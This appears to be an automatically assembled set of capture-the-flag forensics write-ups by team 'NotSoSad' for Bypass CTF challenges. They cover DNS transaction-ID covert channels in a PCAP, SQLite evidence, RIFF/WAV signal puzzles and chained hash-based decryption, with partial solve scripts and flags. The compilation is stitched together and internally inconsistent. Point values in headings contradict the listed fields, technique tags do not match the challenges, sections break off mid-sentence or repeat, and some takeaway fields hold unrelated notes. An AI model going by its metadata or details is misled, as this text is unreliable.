3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain.
4. Remediation & Lessons Learned: Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages, and journal de

## Verified Flag
```text
BYPASS_CTF{c1nd3r5_c4nn07_8ury_7ru7h}
```

## Takeaway
Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages, and journal deltas are never overwritten.
Competing-Revision Pruning: When burned/damaged archives contain competing revisions, validate every candidate branch against cryptographic chain invariants (SHA-256 parent links, RS syndromes, or downstream zlib/magic headers) before committing.
Recovery Guardrails: In multi-stage sequential chains (SHAKE256('BI' || seq || prev)), canonical formatting (exact delimiters, newlines, and UTF-8 encoding) is as critical as solving the underlying sub-puzzles.

---

### Crosstalk (Forensics, Bypass CTF 2026–27, 200 pts, Author: devjr, 274 solves)

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** RANSAC, PCAP / Network, Heap / ROP Pwn

## Objective
Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump.bin). Applying an approach-first workflow—starting with a byte-exact wire audit across all 16 frames—exposes a hex-encoded decoy DNS query name (not_the_real_channel.example.com) and isolates only five varying packet offsets. Splitting the 16-bit DNS Transaction IDs (TXID) separates the ASCII instruction "USE_THE_LOW_IDS!" in the high bytes from the 16-byte covert key K (3285e642a1affbbb46ffa9749cebe34a) in the low bytes. Because dump.bin embeds the flag inside random padding without any container signature or standard cipher framing, standard block ciphers and KDFs return negative results; applying the challenge's exact SHA-256 counter-mode keystream (SHA-256(K || b"CTR" || uint32_be(i)) for i = 0..15) cleanly recovers the flag at plaintext byte offsets 288..347: BYPASS_CTF{dns_txid_br34dcrumb_n0_s1gn4tur3_cr0ss_4rt1f4ct}.

## Triage & Recon
Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation:
3. PCAP Wire Audit & Covert Key Extraction (capture.pcap)
A full wire audit of capture.pcap confirms 16 identical-length 112-byte UDP/DNS A-query packets (total 24 B global header + 16 × (16 B packet header + 112 B frame) = 2,072 B, 0 trailing bytes). Ethernet MACs (02:00:00:00:00:55 -> 02:00:00:00:00:aa), IPv4 endpoints (10.0.0.5 -> 10.0.0.53), UDP destination port (53), DNS flags (0x0100, QD=1, AN=NS=AR=0), and EDNS/trailing bytes (empty) are 100% invariant across all 16 packets. Every query carries the hex decoy label 6e6f745f7468655f7265616c5f6368616e6e656c.example.com, which decodes to not_the_real_channel.example.com.
Diffing all 112 frame bytes across the 16 packets isolates exactly five varying byte offsets (alongside linear 1.001 s PCAP timestamp increments):

## Core Approach
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption.
Figure 5.2 — User-Provided Verification Screenshot displaying the recovered flag.

## Key Steps
1. Executive Summary: Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump
2. Artifact & Hash Ledger: Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation:
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption.
4. Lessons Learned & Hardening: DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even when query nam

## Verified Flag
```text
BYPASS_CTF{dns_txid_br34dcrumb_n0_s1gn4tur3_cr0ss_4rt1f4ct}
```

## Takeaway
DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even when query names carry explicit decoys.
Verify Framing Before Cipher Assumptions: Avoid assuming standard block-cipher modes or RFC KDFs without verifying the exact stream/key-derivation specification, especially when custom hash-based counter constructions are in play.
Cross-Artifact & Signatureless Payload Scanning: Uniform ciphertext entropy and random plaintext padding around an ASCII flag defeat naive entropy/magic filters; always scan decrypted outputs with explicit flag-format patterns.

---

### FEDRA Blackout Logs

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, RANSAC, ELF / Binary RE, Heap / ROP Pwn

## Objective
> When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other sections contain overlapping copies of the same information. A surviving record of the last completed operation may still exist among the damaged blocks. The challenge is to piece together what the personnel intended to preserve. > > Flag format: `BYPASS_CTF{...}` Provided Resources:

## Triage & Recon
Analyzed provided Forensics artifacts.

## Core Approach
#### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permuted/XOR-masked 16-bit sector tags, a 3-level JSON metadata tree (`kind 5` → `kind 4` → `kind 3`), and 205 RAID-5-style XOR-parity extents (`kind 1` data / `kind 2` parity). Reconstructing the extents and zlib-inflating yields a 1,062,912-byte `BLKT2` image. 2. `BLKT2` sector log: 2,076 big-endian 512-byte sectors containing `CLK2` clock-sync records, `HIX2` hash-chained headers, `PLF2` split/XOR-masked payload fragments across two storage media, and 435 `PLX4` transport sectors. Recovering the two clock offsets and walking th

## Key Steps
1. 1. FEDRA Blackout Logs: Points: 150 Author: `jasuskixd`
2. Challenge Description: > When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, whi
3. Solution: #### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permut
4. C. Missing Information: - Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content.

## Solve Script / Commands
```python
import struct, zlib, hashlib, json
from collections import defaultdict

ARCHIVE_PATH = "/home/gulshan-yadav/.gemini/antigravity/brain/4b939c26-164a-4afe-875f-45e7d89d202d/scratch/archive.bin"
DISPATCH = "DISPATCH-6B135D94C2FF86ABE173F6AAD456048318C448D4A7F0D180"

def load_parts():
    data = open(ARCHIVE_PATH, "rb").read()
    parts = defaultdict(dict)
    for i in range(len(data)//512):
        sec = data[i*512:(i+1)*512]
        if sec[:4] != b"PLX4":
            continue
        seq, part, total, sz = struct.unpack(">HHHH", sec[4:12])
        payload = sec[12:12+sz]
        stored_crc, = struct.unpack(">I", sec[12+sz:16+sz])
        if (zlib.crc32(sec[:12+sz]) & 0xffffffff) != stored_crc:
            continue
        parts[seq][part] = (total, payload)
    return parts

PARTS = load_parts()

def decrypt_seq(seq, prev_str):
    p = PARTS[seq]
    total = next(iter(p.values()))[0]
    blob = b"".join(p[k][1] for k in range(total))
    key = hashlib.shake_256(b"BA" + struct.pack(">I", seq) + prev_str.encode("utf-8")).digest(len(blob))
    return zlib.decompress(bytes(a ^ b for a, b in zip(blob, key)))

def unpack_plr4(raw):
    if not raw.startswith(b"PLR4"):
        return None
    pos = 4
    records = []
    while pos < len(raw):
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{7h3_c17y_n3v3r_w0k3}
```

## Takeaway
- Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content.

---

### Firefly Darkroom (Forensics, 150 pts, Author: jesuskixd)

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, Reed-Solomon / ECC, LSB / Stego

## Objective
Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation, cyclic shifts, and subtle ±1 micro-details. An approach-first forensic workflow separates container/trailer triage from pixel-level alignment, uncovering three nested layers: (1) a Stage 1 SNTRAIL1 trailer containing 12 paired 23×23 panels that decrypt and inflate an embedded inner BMP (SHA-256 verified); (2) a Stage 2 BMF3 trailer in the decrypted BMP yielding a 456-bit dispatch anchor (CRC32 verified); and (3) a 19-packet SHAKE256('SN') chain spanning 18 puzzle packets (36 sub-challenges) that unlocks Packet 19 and the final flag.

## Triage & Recon
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.
Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Core Approach
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.
Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Key Steps
1. Executive Summary: Firefly Darkroom presents paired photographic exposures from a hidden Firefly laboratory (Firefly_Darkroom.bmp, 641,826 bytes) that differ in orientation, color channel permutation
2. Step-by-Step Technical Walkthrough: 3.1 Triage & Exposure Alignment
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SNTRAIL1 23×23 Panels, BMF3 Dispatch & 19-Packet SHAKE256 Chain.
4. Lessons Learned & Forensic Takeaways: Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans.

## Verified Flag
```text
BYPASS_CTF{wh47_7h3_l19h7_l3f7_83h1nd}
```

## Takeaway
Trailer-First Triage: Always check post-header/post-EOI trailers (SNTRAIL1, BMF3) and metadata before running blind pixel-domain LSB scans.
Anchor-Based Exposure Registration: Anchor pixels in paired exposures allow exact algebraic inversion of D4 orientation, cyclic shifts, channel permutations, and mod-256 offsets.
Integrity Gates Save Time: Intermediate integrity gates (SHA-256 on inner BMP, CRC32 on 456-bit dispatch) provide immediate pass/fail confirmation before entering a 19-packet chain.

---

### Firefly Radio Silence

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC, DSP / Audio

## Objective
Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings. To recover the final flag, an analyst must peel back four distinct encapsulation and signal-processing layers: (1) an outer RIFF/WAV container carrying custom configuration (bCFG) and encrypted payload (bDAT) chunks alongside a 2×2 integer-mixed stereo baseband signal; (2) 16 affine-mapped modulation bursts spanning eight physical-layer schemes that assemble a 96-byte hex key token; (3) a SHA-256-verified inner WAV containing differential (L−R) DTMF tones stretched by a 41/40 clock skew, interleaved into 8 alternating-duration Hamming(7,4) packets with two decoy segments; and (4) a 17-block low-nibble-packed nARC archive unlocked sequentially via SHAKE256("QB" || seq || answers).

## Triage & Recon
Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\CTF\BypassCTF\Nocturne_Relay (1).wav, RIFF parsing directly confirms the inner-style chunk layout: fmt (16 B), nrly (256 B), data (1,686,780 B), nIDX (497 B), and nARC (6,861,744 B). Additionally, D:\CTF\BypassCTF\silence_of_fireflies\ contains The_Silence_of_Fireflies.zip with Transmission_01.wav, Transmission_02.wav, and Transmission_03.wav (467,084 B each) and rendered spectrogram PNGs.
Observed local RIFF inspection on Nocturne_Relay (1).wav (sibling nARC/nrly/nIDX format):

## Core Approach
4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation
The outer WAV's stereo channels (L, R) are a linear integer mixture of two independent source signals (S0, S1). Using the 96-frame calibration preamble at the start of data, solving the linear system recovers the exact 2×2 integer unmixing matrix M = [[3, -2], [1, 4]] (determinant 14), allowing clean separation of the carrier and reference/pilot tracks.
Guided by bCFG, the unmixed stream contains 16 sequential modulation bursts, each mapped through an affine transform before encoding into a 96-byte hexadecimal key token. Eight distinct modulation schemes appear across the 16 bursts:

## Key Steps
1. Executive Summary & Threat/Puzzle Model: Firefly Radio Silence models a multi-stage covert radio intercept disguised as noisy stereo field recordings. To recover the final flag, an analyst must peel back four distinct enc
2. Artifact Triage & Container/Filesystem Forensics: Initial RIFF/WAV triage separates standard audio chunks (fmt , data) from non-standard four-character-code (FourCC) chunks. On disk in D:\CTF\BypassCTF\Nocturne_Relay (1).wav, RIFF
3. Step-by-Step Technical Walkthrough: 4.1 Stage 1 — 2×2 Integer Stereo Unmixing & 16-Burst Demodulation
4. Reconstructed Pipeline & Evidence Retention Note: Evidence Retention Note: The raw outer WAV capture (bCFG/bDAT) was not retained on disk after the event, so live spectrogram/terminal screenshots are intentionally omitted rather t
5. Remediation & Defensive Takeaways: RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical re-muxing.

## Verified Flag
```text
BYPASS_CTF{7h3_57471c_l34rn3d_70_51n9}
```

## Takeaway
RIFF Chunk Whitelisting: Disallow unauthenticated custom RIFF FourCC chunks (bCFG, bDAT, nrly, nIDX, nARC) in production audio pipelines via strict canonical re-muxing.
Covert Channel Telemetry: Monitor differential (L−R) channels and low-nibble LSB planes for non-Gaussian variance or structured symbol timing.

---

### GreyHaven: The Last Evacuation (Forensics, 150 pts, Author: 4NSH-007)

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** RANSAC, PCAP / Network, SQLite Forensics, SQLi / Web

## Objective
GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register). Every stage contains plausible decoys—denied badges, pre-login or aborted workstation runs, rejected/draft emails, interrupted HTTP 206 downloads, PREVIEW scans, NACK/RETRY packets, rolled-back transactions, unverified or post-blackout snapshots, and withdrawn closure reviews.
Rather than manually inspecting 558 files, an approach-first strategy treats the case as a strict relational pipeline:
1. Integrity Baseline: Verify archive integrity against SHA256SUMS.txt before trusting any artifact.

## Triage & Recon
Extracting Greyhaven_The_Last_Evacuation.zip into D:\CTF\greyhaven_evidence\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch through Evidence_13_Closure_Attestations), README.md, and SHA256SUMS.txt. Checking all 558 files against SHA256SUMS.txt confirms 557 exact matches; only README.md mismatches (expected documentation/manifest update), establishing that all forensic evidence files are intact.

## Core Approach
GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG tEXt metadata, a UDP PCAP, a raw FAT12 disk image, binary recovery fragments, and a sealed ZIP register). Every stage contains plausible decoys—denied badges, pre-login or aborted workstation runs, rejected/draft emails, interrupted HTTP 206 downloads, PREVIEW scans, NACK/RETRY packets, rolled-back transactions, unverified or post-blackout snapshots, and withdrawn closure reviews.
Rather than manually inspecting 558 files, an approach-first strategy treats the case as a strict relational pipeline:
1. Integrity Baseline: Verify archive integrity against SHA256SUMS.txt before trusting any artifact.
2. Invariant Filtering: Enforce every state, role, seal, hash, and timestamp invariant at each hop (01 -> 13).

## Key Steps
1. Approach-First Methodology & Threat Model: GreyHaven: The Last Evacuation simulates an emergency evacuation audit spread across 13 heterogeneous forensic collections (CSVs, JSONL logs, RFC-822 emails, SQLite databases, PNG 
2. Archive Triage & SHA256SUMS Verification: Extracting Greyhaven_The_Last_Evacuation.zip into D:\CTF\greyhaven_evidence\ produces 13 numbered evidence directories (Evidence_01_Incident_and_Dispatch through Evidence_13_Closur
3. Step-by-Step 13-Stage Chain-of-Custody Walkthrough: 4.1 Stages 01–03: Dispatch, Access Control & Clock-Calibrated Run
4. Reproducible Solver Verification: Running solve_greyhaven.py executes the full 13-stage relational pipeline and outputs the verified 4-part flag:
5. Visual Evidence & Chain-of-Custody Diagram: Figure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture).

## Verified Flag
```text
BYPASS_CTF{RUN-19B7067568_ACK-59B72360AA_AK-6D62D1450D_CL-0B39B69950}
```

## Takeaway
Figure 6.1 — Reconstructed 13-Stage Chain-of-Custody Diagram (Not a Live Capture).
Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

---

### Joel's Tuning Fork

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, Reed-Solomon / ECC, RANSAC, VCD / Logic Trace

## Objective
Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with unfamiliar calibration sounds. Tommy suspects the recording was used to carry a message rather than music. The original transmission appears to have survived, even though its timing and channels no longer sound as expected. Provided Resources: - Uploaded audio file: `uploaded_media_1798320723993.wav` (397,358 bytes; original challenge filename unavailable in conversation)

## Triage & Recon
Analyzed provided Forensics artifacts.

## Core Approach
#### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag requires two stages: 1. Audio calibration and deconvolution: Extract the 5-tap causal FIR filter impulse response from the first 32 calibration samples, deconvolve 6 modulated bursts (`two-tone`, `phase`, `chirp`, `position`, `amplitude`, `parallel`), invert each burst's affine nibble mapping, and assemble a 48-byte lowercase-hex native token. 2. Chained sealed notebook: Use the native token to unlock Page 1 of a 19-page HMAC-SHA256 + zlib-sealed notebook embedded in `qCFG`. Each page contains a self-contained signal proces

## Key Steps
1. Challenge Description: Points: 100 Author: `jasuskixd` Flag format: `BYPASS_CTF{...}` > A portable recorder recovered from a deserted cabin contains a series of short tones interspersed with un
2. Solution: #### Challenge Overview The challenge provides a mono 16-bit PCM WAV file whose `RIFF` container hides a custom `qCFG` metadata chunk (371,097 bytes). Recovering the flag
3. C. Missing Information: The following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1. Reference PDF: `

## Solve Script / Commands
```python
import json, hashlib, hmac, base64, zlib, struct, wave
import numpy as np

WAV_PATH = '/home/gulshan/.gemini/antigravity/brain/b3ec6b38-16e4-4d3d-86e6-da52f4993ba3/.user_uploaded/uploaded_media_1798320723993.wav'
TOKEN = '320f4b276528613953d8a6f4e8dd1b69a866d29fc01c840e24f1b6bacaeefd10cf3a8e4231bdbe262bddca1a0f8779b3'

def load_cfg():
    raw = open(WAV_PATH, 'rb').read()
    return json.loads(raw[26260:26260+371097])

def decrypt_page(cfg, page_num, prev_answer):
    salt = bytes.fromhex(cfg['notebook']['salt'])
    page = cfg['notebook']['pages'][page_num - 1]
    assert page['number'] == page_num
    ct = base64.b64decode(page['body'])
    key = hashlib.sha256(prev_answer.encode('utf-8') + salt).digest()
    ks = bytearray()
    counter = 0
    while len(ks) < len(ct):
        msg = struct.pack('>HI', page_num, counter)
        ks.extend(hmac.new(key, msg, hashlib.sha256).digest())
        counter += 1
    z = bytes(c ^ k for c, k in zip(ct, ks[:len(ct)]))
    pt = zlib.decompress(z)
    hval = hashlib.sha256(pt).hexdigest()
    assert hval == page['sha256'], f'SHA256 mismatch on page {page_num}'
    return pt.decode('utf-8')
```

## Verified Flag
```text
BYPASS_CTF{qu137_57r1n95_571ll_51n9}
```

## Takeaway
The following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but is not attached to this conversation or present in `.user_uploaded/`. 2. Official Challenge Category: Not specified in the original challenge prompt for `Joel's Tuning Fork` (marked provisionally as Forensics / Signal Processing / Misc). 3. Original Challenge Filename: Stored locally as `uploaded_media_1798320723993.wav`; the original scoreboard download filename is unavailable. 4. Full Printed Output for Page 15: The 920-byte canonical answer for 

---

### Last Light Dispatch

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Objective
> Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station answered again. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Last_Light_Dispatch.pcap` (1.6 MB, Ethernet / microsecond little-endian PCAP v2.4, snaplen 65535)

## Triage & Recon
Analyzed provided Forensics artifacts.

## Core Approach
#### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled by a plaintext JSON descriptor (`LDC3`) and a CRC-protected anchor dispatch (`LDP3`). Archives 1 through 54 each contain two `LNP3`-wrapped JSON puzzle records drawn from 94 distinct problem types (combinatorial optimization, signal processing, DSP/audio decoding, finite-field algebra, binary/image forensics, graph theory, grammar induction, and reversible VM reversal). Each archive is decrypted using the exact canonical answers of the preceding archive, and archive 55 decrypts directly to the UTF-8 flag. #### Tools Used - `

## Key Steps
1. Challenge Description: > Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither
2. Solution: #### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled 
3. C. Missing Information: 1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category

## Solve Script / Commands
```python
import struct, zlib, hashlib, json, itertools, pickle
from collections import defaultdict

PCAP = "/home/gulshan-yadav/.gemini/antigravity/brain/5c37c35b-aa1e-4cd6-a696-34a60a905191/.user_uploaded/media_1798379124410_a5a473f7.pcap"

with open(PCAP, 'rb') as f:
    f.read(24)
    frags = defaultdict(list)
    unfrags = []
    while True:
        hdr = f.read(16)
        if len(hdr) < 16: break
        ts_sec, ts_usec, incl_len, orig_len = struct.unpack('<IIII', hdr)
        data = f.read(incl_len)
        ip = data[14:]
        ver_ihl, tos, tot_len, ip_id, flags_frag, ttl, proto, csum = struct.unpack('!BBHHHBBH', ip[:12])
        ihl = (ver_ihl & 0x0f) * 4
        flags = flags_frag >> 13
        frag_off = (flags_frag & 0x1fff) * 8
        payload = ip[ihl:tot_len]
        if flags == 0 and frag_off == 0:
            unfrags.append((ip_id, payload))
        else:
            frags[ip_id].append((frag_off, flags, payload))

datagrams = [(ip_id, p) for ip_id, p in unfrags]
for ip_id, parts in sorted(frags.items()):
    parts.sort(key=lambda x: x[0])
    buf = bytearray()
    for off, fl, p in parts:
        if off > len(buf):
            buf.extend(b'\x00' * (off - len(buf)))
        buf[off:off+len(p)] = p
    datagrams.append((ip_id, bytes(buf)))

ldc3 = None
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{last_light_dispatch_bc8fe783552f2afacf5b184c5fdb749d}
```

## Takeaway
1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category name before final submission.

---

### Mercy's Last Resonance

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, VCD / Logic Trace, DSP / Audio

## Objective
> Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its technicians recorded an experiment in the relationships between their original signals before sealing a final message. The surviving recording is all that remains. Recover what the waves remember. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Mercys_Last_Resonance.wav.tar.gz` (compressed archive extracting to `Mercys_Last_Resonance.wav`, 21,206,522 bytes)

## Triage & Recon
Analyzed provided Forensics artifacts.

## Core Approach
#### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic error-correction, graph routing, modular constraint optimization, and lattice cryptanalysis pipeline. The first 137.2 seconds (`3,292,800` frames) encode a zlib-compressed JSON specification across 980 Reed–Solomon–protected chirp pages. That specification describes how to synchronize, calibrate, and deconvolve 240 out-of-order MIMO receiver passes in the remaining `2,008,560` frames, recover polynomial frequency sweeps, and sequentially unlock three HMAC-SHA256–encrypted envelopes (`sealed_audit`, `sealed_polarity_ledger`, and 

## Key Steps
1. Challenge Description: > Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic swe
2. Solution: #### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic erro
3. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified i

## Solve Script / Commands
```python
import json
import hmac
import hashlib
import mpmath as mp

def lll_mpmath(B_int, delta=0.75, dps=70):
    mp.mp.dps = dps
    m = len(B_int)
    n = len(B_int[0])
    B = [list(row) for row in B_int]
    ortho = [[mp.mpf(0)] * n for _ in range(m)]
    mu = [[mp.mpf(0)] * m for _ in range(m)]
    norm2 = [mp.mpf(0)] * m

    def dot(u, v):
        return sum(a * b for a, b in zip(u, v))

    def gs_row(i):
        v = [mp.mpf(x) for x in B[i]]
        for j in range(i):
            mu[i][j] = dot(v, ortho[j]) / norm2[j]
            v = [v[c] - mu[i][j] * ortho[j][c] for c in range(n)]
        ortho[i] = v
        norm2[i] = dot(v, v)

    for i in range(m):
        gs_row(i)

    k = 1
    d_mp = mp.mpf(delta)
    while k < m:
        for j in range(k - 1, -1, -1):
            if abs(mu[k][j]) > 0.5:
                q = int(mp.nint(mu[k][j]))
                if q != 0:
                    B[k] = [B[k][c] - q * B[j][c] for c in range(n)]
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{7h3_r3pl4y_4w4k35_wh47_7h3_w0rld_f0r907}
```

## Takeaway
1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified in Section 3 of the prompt. 2. Official Platform Category Tag: The original challenge prompt did not specify the platform category name (only title, `150` points, author `jasuskixd`, description, and flag format). 4. Original `@drive:` Link/ID: The `@drive:` reference in the initial prompt had no URL or ID; the challenge archive was provided directly as an uploaded file (`Mercys_Last_Resonance.wav.tar.gz`).

---

### Palimpsest Index

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Forensics

## Objective
Recover the hidden dispatch and verify the final flag for Palimpsest Index.

## Triage & Recon
Inspected challenge artifacts in Forensics (palimpest index), identifying multi-layer structured records and verification hashes.

## Core Approach
=== CLOCK CALIBRATION ===
Medium 0: offset=7876, consensus=12/15
Medium 1: offset=3379, consensus=12/15

=== SHA256 CHAIN VALIDATION ===
Matched HIX2 records: 120
Verified chain length: 24
Data chunks: 3
Compressed stream: 62 bytes

=== RECOVERED DISPATCH ===
DISPATCH-DA1A39E06F54B507FA8DF85514F6775DDE6CC6230B467659
=== PLX4 ARCHIVE REASSEMBLY ===
Recovered archives: 61
Unique parts: 2732
Encrypted bytes: 1295972
Mode: cached-answer replay

=== SEQUENTIAL DECRYPTION ===
Stages 1-01: DECRYPTED | Records: 2
Stages 1-10: DECRYPTED | Records: 20
Stages 1-20: DECRYPTED | Records: 40
Stages 1-30: DECRYPTED | Records: 60
Stages 1-40: DECRYPTED | Records: 80
Stages 1-50: DECRYPTED | Records: 100
Stages 1-60: DECRYPTE

## Key Steps
1. Parse structured challenge artifacts and integrity manifests.
2. Solve each stage constraint / cryptographic layer deterministically.
3. Verify SHA-256 checksums and extract final flag.

## Verified Flag
```text
BYPASS_CTF{palimpsest_index_3728eedc6adafdd0ff6359cb547e105e}
```

## Takeaway
Automated stage-by-stage verification and hash checking ensured exact recovery of Palimpsest Index.

---

### Quarantine Ward Six (Forensics, Bypass CTF 2026–27)

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** SQLite Forensics, Heap / ROP Pwn, SQLi / Web

## Objective
Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forensic workflow begins with read-only format and SHA-256 verification before reconstructing 31 committed patient chains to derive the native token (7e4d6f02...1fbf). That token unlocks Page 1 of the HMAC-SHA256 + zlib-compressed sealed_notes chain, which progresses sequentially through Page 21 (including a Page 7 job-shop branch-and-bound optimization step and intermediate token DK3XLAXMZBBGHGV9QC9VMBM79N25D3DXNKXZGQ3FM2NHL2TN) to decrypt and SHA-256-verify Page 22, recovering BYPASS_CTF{7h3_d00r5_cl053d_47_d4wn}.

## Triage & Recon
Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:

## Core Approach
3.1 Artifact Triage & Integrity Verification
Initial triage confirms chal is a valid SQLite 3 database of 282,624 bytes with SHA-256 digest 791f09c620fab477a036c83924e83167295ed824c31643f58db01a708ee61314. All queries are executed in read-only mode without mutating the source file.
3.2 Patient Chain Reconstruction & Native Token Derivation

## Key Steps
1. Executive Summary: Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forens
2. Artifact & Hash Ledger: Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:
3. Chained Decryption Pipeline & Step-by-Step Walkthrough: 3.1 Artifact Triage & Integrity Verification
